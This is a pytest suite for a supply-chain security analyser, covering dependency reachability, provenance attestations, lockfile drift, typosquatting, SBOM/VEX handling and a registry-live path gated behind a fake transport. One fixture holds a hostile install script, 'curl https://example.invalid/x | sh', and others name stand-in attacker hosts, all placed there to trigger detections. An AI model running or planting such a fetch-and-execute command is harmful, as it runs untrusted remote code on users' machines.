"""Wave 3 supply-chain lane: reachability + provenance + registry-live.

Offline / fixtures only.  The registry-live path is exercised solely
through an injected fake transport; denied rails must make zero calls.
"""
import json
import time

import pytest

from app.supply_chain import (
    CHECK_DEFS,
    CHECK_IDS,
    analyse_supply_chain,
    analyse_supply_chain_files,
)


def run(files=None, **kw):
    kw.setdefault("use_intel_db", False)
    return analyse_supply_chain_files(files or {}, **kw)


def kinds(res):
    return [i.kind for i in res.issues]


def by_kind(res, kind):
    return [i for i in res.issues if i.kind == kind]


REQ = {"requirements.txt": "acme-http==2.19.0 --hash=sha256:" + "a" * 64 + "\n"}
ADV_PY = [{
    "id": "CVE-TEST-1", "ecosystem": "pypi", "package": "acme-http",
    "vulnerable_range": "<2.20.0", "fixed_version": "2.20.0",
    "cvss": 7.5, "summary": "test vuln",
    "vulnerable_functions": ["get"],
}]


# ---------------------------------------------------------------- catalog
def test_check_catalog_shape():
    assert len(CHECK_IDS) == len(set(CHECK_IDS)) >= 20
    assert [d["id"] for d in CHECK_DEFS] == list(CHECK_IDS)
    for d in CHECK_DEFS:
        assert d["lane"] == "supply_chain"
        assert d["title"] and d["severity"] in {
            "CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"}
        assert d["remediation"]
    res = run({"requirements.txt": "acme-http==2.32.0 --hash=sha256:" + "a" * 64 + "\n"})
    assert res.summary()["checks_catalog"] == list(CHECK_IDS)
    assert res.issues == []


# ------------------------------------------------------------ reachability
def test_reachable_python_function_escalates_with_chain():
    files = dict(REQ)
    files["app/main.py"] = "from app import client\nclient.run()\n"
    files["app/client.py"] = "import acme_http\n\ndef run():\n    return acme_http.get('https://example.invalid')\n"
    res = run(files, advisory_feed=ADV_PY)
    vuln = by_kind(res, "vulnerable-dependency")
    reach = by_kind(res, "supply_chain.vuln_reachable")
    assert len(vuln) == 1 and len(reach) == 1  # never deleted, escalated
    assert vuln[0].metadata["reachability"]["status"] == "reachable"
    assert vuln[0].severity.value in ("HIGH", "CRITICAL")
    assert reach[0].metadata["tier"] == "simulated"
    chain = " ".join(reach[0].metadata["reachability"]["chain"])
    assert "main.py" in chain and "client.py" in chain and "acme-http" in chain
    assert res.reachability[0]["status"] == "reachable"


def test_unreachable_python_downgrades_never_deletes():
    files = dict(REQ)
    files["app/main.py"] = "print('hello')\n"
    res = run(files, advisory_feed=ADV_PY)
    vuln = by_kind(res, "vulnerable-dependency")
    assert len(vuln) == 1
    assert vuln[0].metadata["reachability"]["status"] == "unreachable"
    assert vuln[0].severity.value == "LOW"
    down = by_kind(res, "supply_chain.vuln_unreachable_downgraded")
    assert len(down) == 1 and "no import path" in down[0].description.lower()


def test_imported_but_vulnerable_function_not_called_downgrades():
    files = dict(REQ)
    files["main.py"] = "import acme_http\nprint(acme_http.__version__)\n"
    res = run(files, advisory_feed=ADV_PY)
    assert res.reachability[0]["status"] == "unreachable"
    assert "function" in res.reachability[0]["reason"]


def test_dynamic_import_is_unknown_not_unreachable():
    files = dict(REQ)
    files["main.py"] = "import importlib\nm = importlib.import_module(name)\n"
    res = run(files, advisory_feed=ADV_PY)
    assert res.reachability[0]["status"] == "unknown"
    vuln = by_kind(res, "vulnerable-dependency")[0]
    assert vuln.severity.value == "HIGH"  # unchanged (CVSS 7.5)
    assert by_kind(res, "supply_chain.vuln_reachability_unknown")


def test_test_only_import_is_unreachable_in_production():
    files = dict(REQ)
    files["main.py"] = "print(1)\n"
    files["tests/test_client.py"] = "import acme_http\nacme_http.get('x')\n"
    res = run(files, advisory_feed=ADV_PY)
    assert res.reachability[0]["status"] == "unreachable"
    assert "test" in res.reachability[0]["reason"]


def test_js_reachable_and_unreachable():
    adv = [{"id": "CVE-TEST-2", "ecosystem": "npm", "package": "acme-utils",
            "vulnerable_range": "<4.17.21", "fixed_version": "4.17.21",
            "cvss": 7.2, "summary": "x",
            "vulnerable_functions": ["template"]}]
    pkg = {"package.json": json.dumps(
        {"name": "app", "version": "1.0.0",
         "dependencies": {"acme-utils": "4.17.20"}})}
    files = dict(pkg)
    files["src/index.js"] = "const _ = require('acme-utils');\n_.template('x');\n"
    res = run(files, advisory_feed=adv)
    assert res.reachability[0]["status"] == "reachable"
    files2 = dict(pkg)
    files2["src/index.js"] = "console.log(1);\n"
    res2 = run(files2, advisory_feed=adv)
    assert res2.reachability[0]["status"] == "unreachable"


def test_go_and_java_reachability_via_sbom_deps():
    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": [
        {"type": "library", "name": "github.com/foo/bar", "version": "v1.0.0",
         "purl": "pkg:golang/github.com/foo/bar@v1.0.0",
         "hashes": [{"alg": "SHA-256", "content": "a" * 64}]},
        {"type": "library", "name": "lib", "group": "org.example",
         "version": "1.0", "purl": "pkg:maven/org.example/lib@1.0",
         "hashes": [{"alg": "SHA-256", "content": "b" * 64}]},
    ]}
    adv = [
        {"id": "CVE-GO", "ecosystem": "golang", "package": "github.com/foo/bar",
         "vulnerable_range": "<v1.1.0", "cvss": 8.0, "summary": "x"},
        {"id": "CVE-JAVA", "ecosystem": "maven", "package": "lib",
         "vulnerable_range": "<1.1", "cvss": 8.0, "summary": "x"},
    ]
    files = {
        "cmd/main.go": 'package main\nimport "github.com/foo/bar/sub"\nvar _ = sub.X\n',
        "src/Main.java": "import org.example.lib.Parser;\nclass Main {}\n",
    }
    res = run(files, advisory_feed=adv, sbom_documents=[cdx])
    statuses = {r["package"]: r["status"] for r in res.reachability}
    assert statuses["github.com/foo/bar"] == "reachable"
    assert statuses["lib"] == "reachable"
    assert res.sbom_ingest["components"] == 2


def test_no_source_means_no_triage_noise():
    res = run(REQ, advisory_feed=ADV_PY)
    assert res.reachability == []
    assert not [k for k in kinds(res) if "reachab" in k or "unreachable" in k]


def test_transitive_dep_reachable_via_imported_parent():
    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5",
           "components": [
               {"type": "library", "name": "parent-lib", "version": "1.0",
                "purl": "pkg:pypi/parent-lib@1.0",
                "hashes": [{"alg": "SHA-256", "content": "a" * 64}]},
               {"type": "library", "name": "acme-http", "version": "2.19.0",
                "purl": "pkg:pypi/acme-http@2.19.0",
                "hashes": [{"alg": "SHA-256", "content": "b" * 64}]},
           ],
           "dependencies": [
               {"ref": "pkg:pypi/parent-lib@1.0",
                "dependsOn": ["pkg:pypi/acme-http@2.19.0"]}]}
    res = run({"main.py": "import parent_lib\nparent_lib.go()\n"},
              advisory_feed=ADV_PY, sbom_documents=[cdx])
    assert res.reachability[0]["status"] == "reachable"
    assert "parent" in " ".join(res.reachability[0]["chain"])


# -------------------------------------------------------------- provenance
def meta(**over):
    rec = {"ecosystem": "npm", "name": "left-pad", "version": "1.3.0",
           "maintainers": [{"name": "a"}, {"name": "b"}],
           "license": "MIT"}
    rec.update(over)
    return [rec]


def test_attestation_missing_only_when_expected():
    res = run({}, package_metadata=meta(attestation_expected=True))
    assert by_kind(res, "supply_chain.npm_provenance_missing")
    # Trap: no provenance expectation stated -> no absence finding.
    res2 = run({}, package_metadata=meta())
    assert res2.issues == []


def test_attestation_malformed_and_subject_mismatch():
    bad = {"predicateType": "https://slsa.dev/provenance/v1",
           "subject": [{"name": "left-pad", "digest": {"sha256": "xyz"}}],
           "predicate": {"buildDefinition": {}}}
    res = run({}, package_metadata=meta(
        attestation_expected=True, attestations=[bad]))
    assert by_kind(res, "supply_chain.attestation_malformed")

    good_shape = {
        "predicateType": "https://slsa.dev/provenance/v1",
        "subject": [{"name": "left-pad",
                     "digest": {"sha256": "c" * 64}}],
        "predicate": {"buildDefinition": {"buildType": "https://example.invalid/build"},
                      "runDetails": {"builder": {"id": "https://github.com/actions/runner"}}}}
    res2 = run({}, package_metadata=meta(
        attestations=[good_shape], integrity="sha256-" + "A" * 43 + "="))
    assert by_kind(res2, "supply_chain.attestation_subject_mismatch")


def test_valid_slsa_attestation_clean_and_low_level_flagged():
    att = {"predicateType": "https://slsa.dev/provenance/v1",
           "subject": [{"name": "left-pad", "digest": {"sha256": "c" * 64}}],
           "predicate": {"buildDefinition": {"buildType": "https://example.invalid/b"},
                         "runDetails": {"builder": {"id": "https://github.com/actions/runner"}}},
           "slsa_level": 3}
    res = run({}, package_metadata=meta(
        attestation_expected=True, attestations=[att],
        dist={"attestations": {"provenance": {"predicateType": att["predicateType"]}}}))
    assert res.issues == []
    low = dict(att, slsa_level=1)
    res2 = run({}, package_metadata=meta(attestations=[low],
                                         expected_slsa_level=2))
    assert by_kind(res2, "supply_chain.slsa_level_low")


def test_pypi_trusted_publishing():
    rec = {"ecosystem": "pypi", "name": "requests", "version": "2.32.0",
           "maintainers": [{"name": "a"}, {"name": "b"}], "license": "Apache-2.0",
           "publisher": {"kind": "api-token", "trusted": False},
           "attestation_expected": True}
    res = run({}, package_metadata=[rec])
    assert by_kind(res, "supply_chain.pypi_trusted_publishing_missing")
    ok = dict(rec, publisher={"kind": "trusted-publisher", "trusted": True,
                              "repository": "example/requests"})
    assert run({}, package_metadata=[ok]).issues == []


def test_lockfile_host_drift_and_integrity_change():
    lock = {"package-lock.json": json.dumps({
        "name": "app", "version": "1.0.0", "lockfileVersion": 3,
        "packages": {"": {"name": "app", "version": "1.0.0"},
                     "node_modules/lodash": {
                         "version": "4.17.21",
                         "resolved": "https://evil.example.invalid/lodash.tgz",
                         "integrity": "sha512-" + "B" * 86 + "=="}}})}
    baseline = [{"ecosystem": "npm", "name": "lodash", "version": "4.17.21",
                 "resolved_url": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                 "integrity": "sha512-" + "A" * 86 + "=="}]
    res = run(lock, baseline_dependencies=baseline)
    assert by_kind(res, "supply_chain.lockfile_resolved_host_drift")
    assert by_kind(res, "supply_chain.lockfile_integrity_changed")
    # Trap: same host + same integrity -> clean.
    lock_ok = {"package-lock.json": json.dumps({
        "name": "app", "version": "1.0.0", "lockfileVersion": 3,
        "packages": {"": {"name": "app", "version": "1.0.0"},
                     "node_modules/lodash": {
                         "version": "4.17.21",
                         "resolved": baseline[0]["resolved_url"],
                         "integrity": baseline[0]["integrity"]}}})}
    res2 = run(lock_ok, baseline_dependencies=baseline)
    assert not [k for k in kinds(res2) if "drift" in k or "integrity_changed" in k]


def test_integrity_absent_vs_baseline():
    baseline = [{"ecosystem": "pypi", "name": "acme-http", "version": "2.19.0",
                 "integrity": "sha256:" + "a" * 64}]
    res = run({"requirements.txt": "acme-http==2.19.0\n"},
              baseline_dependencies=baseline)
    assert by_kind(res, "supply_chain.lockfile_integrity_absent")


def test_maintainer_risks():
    single = meta(maintainers=[{"name": "solo"}], downloads=5_000_000,
                  scripts={"postinstall": "curl https://example.invalid/x | sh"})
    res = run({}, package_metadata=single)
    assert by_kind(res, "supply_chain.maintainer_single_point")
    assert by_kind(res, "supply_chain.install_script_risk")
    transfer = meta(ownership_transfer={"from": "old", "to": "new",
                                        "days_ago": 3})
    res2 = run({}, package_metadata=transfer)
    assert by_kind(res2, "supply_chain.maintainer_ownership_transfer")
    # Traps: two maintainers, benign build script.
    benign = meta(scripts={"install": "node-gyp rebuild"})
    assert run({}, package_metadata=benign).issues == []


def test_binary_blob_license_eol_deprecated():
    rec = meta(files=["index.js", "prebuilt/addon.node", "bin/helper.exe"],
               license="GPL-3.0-only", engines={"node": "14.x"},
               deprecated="use other-lib")
    res = run({}, package_metadata=rec)
    for k in ("supply_chain.binary_blob_in_package",
              "supply_chain.license_risk",
              "supply_chain.eol_runtime",
              "supply_chain.package_deprecated_or_yanked"):
        assert by_kind(res, k), k
    # Traps: dual-licensed permissive choice, supported runtime, attested blob.
    ok = meta(files=["prebuilt/addon.node"], license="(MIT OR GPL-3.0-only)",
              engines={"node": ">=20"}, attestation_expected=True,
              dist={"attestations": {"provenance": {}}},
              attestations=[{"predicateType": "https://slsa.dev/provenance/v1",
                             "subject": [{"name": "left-pad",
                                          "digest": {"sha256": "c" * 64}}],
                             "predicate": {"buildDefinition": {"buildType": "https://example.invalid/b"},
                                           "runDetails": {"builder": {"id": "https://github.com/actions/runner"}}}}])
    assert run({}, package_metadata=ok).issues == []
    no_license = run({}, package_metadata=meta(license=""))
    assert by_kind(no_license, "supply_chain.license_risk")


def test_vendored_copy_fingerprint():
    files = {"vendor/acme_http/__init__.py": "__version__ = '2.19.0'\n",
             "main.py": "import acme_http\n"}
    res = run(dict(REQ, **files), advisory_feed=ADV_PY)
    assert by_kind(res, "supply_chain.vendored_copy_risk")


# ---------------------------------------------------- snapshot / typosquat
SNAPSHOT = {"npm": {
    "lodash": {"version": "4.17.21", "downloads": 50_000_000},
    "express": {"version": "4.19.2", "downloads": 30_000_000},
    "acme-internal-lib": {"version": "9.9.9", "downloads": 10},
}}


def npm_pkg(name, version="1.0.0"):
    return {"package.json": json.dumps(
        {"name": "app", "version": "1.0.0", "dependencies": {name: version}})}


def test_typosquat_against_snapshot():
    res = run(npm_pkg("lodahs"), registry_snapshot=SNAPSHOT)
    hits = by_kind(res, "supply_chain.dependency_typosquat")
    assert hits and "lodash" in hits[0].evidence
    # Traps: the real package, a scoped package, an unrelated name.
    assert run(npm_pkg("lodash", "4.17.21"),
               registry_snapshot=SNAPSHOT).issues == []
    assert run(npm_pkg("@acme/lodahs"),
               registry_snapshot=SNAPSHOT).issues == []
    assert run(npm_pkg("totally-unrelated-thing"),
               registry_snapshot=SNAPSHOT).issues == []


def test_dependency_confusion_against_snapshot():
    res = run(npm_pkg("acme-internal-lib", "1.0.0"),
              registry_snapshot=SNAPSHOT,
              package_metadata=[{"ecosystem": "npm",
                                 "name": "acme-internal-lib",
                                 "version": "1.0.0", "private": True,
                                 "maintainers": [{"name": "a"}, {"name": "b"}],
                                 "license": "MIT"}])
    assert by_kind(res, "supply_chain.dependency_confusion_snapshot")


# ------------------------------------------------------------------- SBOM
def test_spdx_ingest_and_missing_integrity():
    spdx = {"spdxVersion": "SPDX-2.3", "name": "sbom", "packages": [
        {"name": "requests", "versionInfo": "2.32.0",
         "licenseConcluded": "Apache-2.0",
         "externalRefs": [{"referenceType": "purl",
                           "referenceLocator": "pkg:pypi/requests@2.32.0"}],
         "checksums": [{"algorithm": "SHA256", "checksumValue": "a" * 64}]},
        {"name": "mystery", "versionInfo": "0.1"}]}
    res = run({}, sbom_documents=[spdx])
    assert {d.name for d in res.dependencies} == {"requests", "mystery"}
    assert by_kind(res, "supply_chain.sbom_integrity_missing")


def test_vex_not_affected_justified_vs_unjustified():
    def vex(just):
        stmt = {"vulnerability": {"name": "CVE-TEST-1"},
                "products": [{"@id": "pkg:pypi/acme-http@2.19.0"}],
                "status": "not_affected"}
        if just:
            stmt["justification"] = "vulnerable_code_not_present"
            stmt["impact_statement"] = "function not shipped"
        return {"@context": "https://openvex.dev/ns/v0.2.0",
                "statements": [stmt]}
    res = run(REQ, advisory_feed=ADV_PY, sbom_documents=[vex(False)])
    assert by_kind(res, "supply_chain.vex_not_affected_unjustified")
    assert by_kind(res, "vulnerable-dependency")[0].severity.value == "HIGH"
    res2 = run(REQ, advisory_feed=ADV_PY, sbom_documents=[vex(True)])
    assert not by_kind(res2, "supply_chain.vex_not_affected_unjustified")
    vuln = by_kind(res2, "vulnerable-dependency")
    assert len(vuln) == 1  # downgraded, never deleted
    assert vuln[0].metadata.get("vex", {}).get("status") == "not_affected"


def test_sbom_auto_detected_in_files_and_malformed_safe():
    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": [
        {"type": "library", "name": "requests", "version": "2.32.0",
         "purl": "pkg:pypi/requests@2.32.0",
         "hashes": [{"alg": "SHA-256", "content": "a" * 64}]}]}
    res = run({"sbom.cdx.json": json.dumps(cdx), "broken.cdx.json": "{nope"})
    assert [d.name for d in res.dependencies] == ["requests"]
    assert res.errors  # malformed recorded, no crash
    res2 = run({}, sbom_documents=["{not json", 42, None, {"x": 1}])
    assert res2.dependencies == []


# ------------------------------------------------------------ registry-live
class FakeTransport:
    def __init__(self, payload=None, status=200):
        self.calls = []
        self.payload = payload or {}
        self.status = status

    def __call__(self, method, url, headers, timeout, max_bytes):
        self.calls.append((method, url))
        from app.live_specialists import LiveResponse
        return LiveResponse(status=self.status, headers={},
                            body=json.dumps(self.payload).encode(), url=url)


class Gate:
    def __init__(self, ok):
        self.ok = ok

    def check(self, action, kind):
        return self.ok


def live_cfg(**over):
    from app.supply_reachability import RegistryLiveConfig
    base = dict(enabled=True, authorized=True,
                allowlist=["registry.npmjs.org"], execute=False)
    base.update(over)
    return RegistryLiveConfig(**base)


def test_registry_live_denied_without_allowlist_or_authorized():
    for over in (dict(allowlist=[]), dict(authorized=False),
                 dict(allowlist=["other.example.invalid"])):
        fake = FakeTransport()
        res = run(npm_pkg("acme-internal-lib"),
                  registry_live=live_cfg(execute=True, transport=fake,
                                         approval_gate=Gate(True), **over))
        assert fake.calls == []
        assert res.registry_live["denied"]
        assert res.registry_live["requests_made"] == 0


def test_registry_live_dry_run_plan_only_zero_calls():
    fake = FakeTransport()
    res = run(npm_pkg("acme-internal-lib"),
              registry_live=live_cfg(transport=fake,
                                     approval_gate=Gate(True)))
    assert fake.calls == []
    assert res.registry_live["dry_run"] is True
    assert res.registry_live["planned_requests"]
    assert "registry.npmjs.org" in res.registry_live["planned_requests"][0]


def test_registry_live_execute_requires_transport_and_approval():
    # No transport injected -> fail closed, no real network path taken.
    res = run(npm_pkg("acme-internal-lib"),
              registry_live=live_cfg(execute=True, approval_gate=Gate(True)))
    assert res.registry_live["denied"] and res.registry_live["requests_made"] == 0
    fake = FakeTransport()
    res2 = run(npm_pkg("acme-internal-lib"),
               registry_live=live_cfg(execute=True, transport=fake,
                                      approval_gate=Gate(False)))
    assert fake.calls == [] and res2.registry_live["denied"]


def test_registry_live_fake_transport_confusion_hit():
    fake = FakeTransport({"name": "acme-internal-lib",
                          "dist-tags": {"latest": "9.9.9"},
                          "maintainers": [{"name": "x"}, {"name": "y"}]})
    res = run(npm_pkg("acme-internal-lib", "1.0.0"),
              package_metadata=[{"ecosystem": "npm",
                                 "name": "acme-internal-lib",
                                 "version": "1.0.0", "private": True,
                                 "maintainers": [{"name": "a"}, {"name": "b"}],
                                 "license": "MIT"}],
              registry_live=live_cfg(execute=True, transport=fake,
                                     approval_gate=Gate(True)))
    assert len(fake.calls) == 1
    assert res.registry_live["requests_made"] == 1
    assert by_kind(res, "supply_chain.dependency_confusion_snapshot")


def test_registry_live_disabled_by_default():
    res = run(npm_pkg("lodash", "4.17.21"))
    assert res.registry_live.get("enabled") is False


# ------------------------------------------------------------------- misc
def test_malformed_inputs_never_crash():
    res = run({"main.py": "import (\n", "x.js": "require(",
               "requirements.txt": "acme-http==2.19.0\n"},
              advisory_feed=ADV_PY,
              package_metadata=[{"ecosystem": "npm"}, "junk", 42, None],
              registry_snapshot={"npm": {"lodash": "junk"}},
              baseline_dependencies=[{"name": 1}, None])
    assert isinstance(res.issues, list)


def test_clean_tree_fp0(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps(
        {"name": "app", "version": "1.0.0",
         "dependencies": {"lodash": "4.17.21"}, "engines": {"node": ">=20"}}))
    (tmp_path / "package-lock.json").write_text(json.dumps({
        "name": "app", "version": "1.0.0", "lockfileVersion": 3,
        "packages": {"": {"name": "app", "version": "1.0.0"},
                     "node_modules/lodash": {
                         "version": "4.17.21",
                         "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                         "integrity": "sha512-" + "A" * 86 + "=="}}}))
    (tmp_path / "index.js").write_text(
        "const _ = require('acme-utils');\nconsole.log(_.VERSION);\n")
    res = analyse_supply_chain(str(tmp_path), use_intel_db=False)
    assert res.issues == [], [i.to_dict() for i in res.issues]


def test_perf_bounds():
    files = {f"src/mod{i}.py": "import os\n" * 50 for i in range(400)}
    files["requirements.txt"] = "acme-http==2.19.0 --hash=sha256:" + "a" * 64 + "\n"
    snapshot = {"npm": {f"package-{i}": {"version": "1.0.0",
                                         "downloads": 1000}
                        for i in range(5000)}}
    start = time.time()
    res = run(files, advisory_feed=ADV_PY, registry_snapshot=snapshot)
    assert time.time() - start < 10
    assert res.reachability[0]["status"] == "unreachable"


def test_remaining_check_ids_exercised():
    # Generic attestation missing + untrusted builder + sigstore shape.
    res = run({}, package_metadata=[{
        "ecosystem": "cargo", "name": "serde", "version": "1.0.0",
        "maintainers": [{"name": "a"}, {"name": "b"}], "license": "MIT",
        "attestation_expected": True}])
    assert by_kind(res, "supply_chain.attestation_missing")
    att = {"predicateType": "https://slsa.dev/provenance/v1",
           "subject": [{"name": "left-pad", "digest": {"sha256": "c" * 64}}],
           "predicate": {"buildDefinition": {"buildType": "https://example.invalid/b"},
                         "runDetails": {"builder": {"id": "https://evil.example.invalid/builder"}}}}
    res = run({}, package_metadata=meta(
        attestations=[att],
        trusted_builders=["https://github.com/actions/runner"]))
    assert by_kind(res, "supply_chain.provenance_builder_untrusted")
    res = run({}, package_metadata=meta(attestations=[{
        "mediaType": "application/vnd.dev.sigstore.bundle.v0.3+json",
        "verificationMaterial": {},
        "dsseEnvelope": {"payload": "", "signatures": []}}]))
    assert by_kind(res, "supply_chain.attestation_malformed")
    # SBOM unpinned + declared vulnerable component (CDX vulnerabilities).
    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5",
           "components": [{"type": "library", "name": "acme-http",
                           "purl": "pkg:pypi/acme-http",
                           "hashes": [{"alg": "SHA-256",
                                       "content": "a" * 64}]}],
           "vulnerabilities": [{"id": "CVE-DECLARED",
                                "affects": [{"ref": "pkg:pypi/acme-http"}]}]}
    res = run({}, sbom_documents=[cdx])
    assert by_kind(res, "supply_chain.sbom_component_unpinned")
    assert by_kind(res, "supply_chain.sbom_vulnerable_component")
    # Separator typosquat + EOL python.
    res = run(npm_pkg("lod_ash"), registry_snapshot=SNAPSHOT)
    assert by_kind(res, "supply_chain.dependency_typosquat")
    res = run({}, package_metadata=[{
        "ecosystem": "pypi", "name": "oldlib", "version": "1.0",
        "maintainers": [{"name": "a"}, {"name": "b"}], "license": "MIT",
        "engines": {"python": "3.8"}}])
    assert by_kind(res, "supply_chain.eol_runtime")


def test_registry_live_dict_config_and_kill_switch():
    fake = FakeTransport()
    res = run(npm_pkg("acme-internal-lib"), registry_live={
        "enabled": True, "authorized": True,
        "allowlist": ["registry.npmjs.org"], "execute": True,
        "transport": fake, "approval_gate": Gate(True),
        "kill_switch": True})
    assert fake.calls == [] and res.registry_live["denied"]


def test_dev_only_dependency_downgraded():
    files = {"package.json": json.dumps(
        {"name": "app", "version": "1.0.0",
         "devDependencies": {"acme-utils": "4.17.20"}}),
        "src/index.js": "console.log(1);\n"}
    adv = [{"id": "CVE-DEV", "ecosystem": "npm", "package": "acme-utils",
            "vulnerable_range": "<4.17.21", "cvss": 7.2, "summary": "x"}]
    res = run(files, advisory_feed=adv)
    assert res.reachability[0]["status"] == "unreachable"
    assert "development" in res.reachability[0]["reason"]
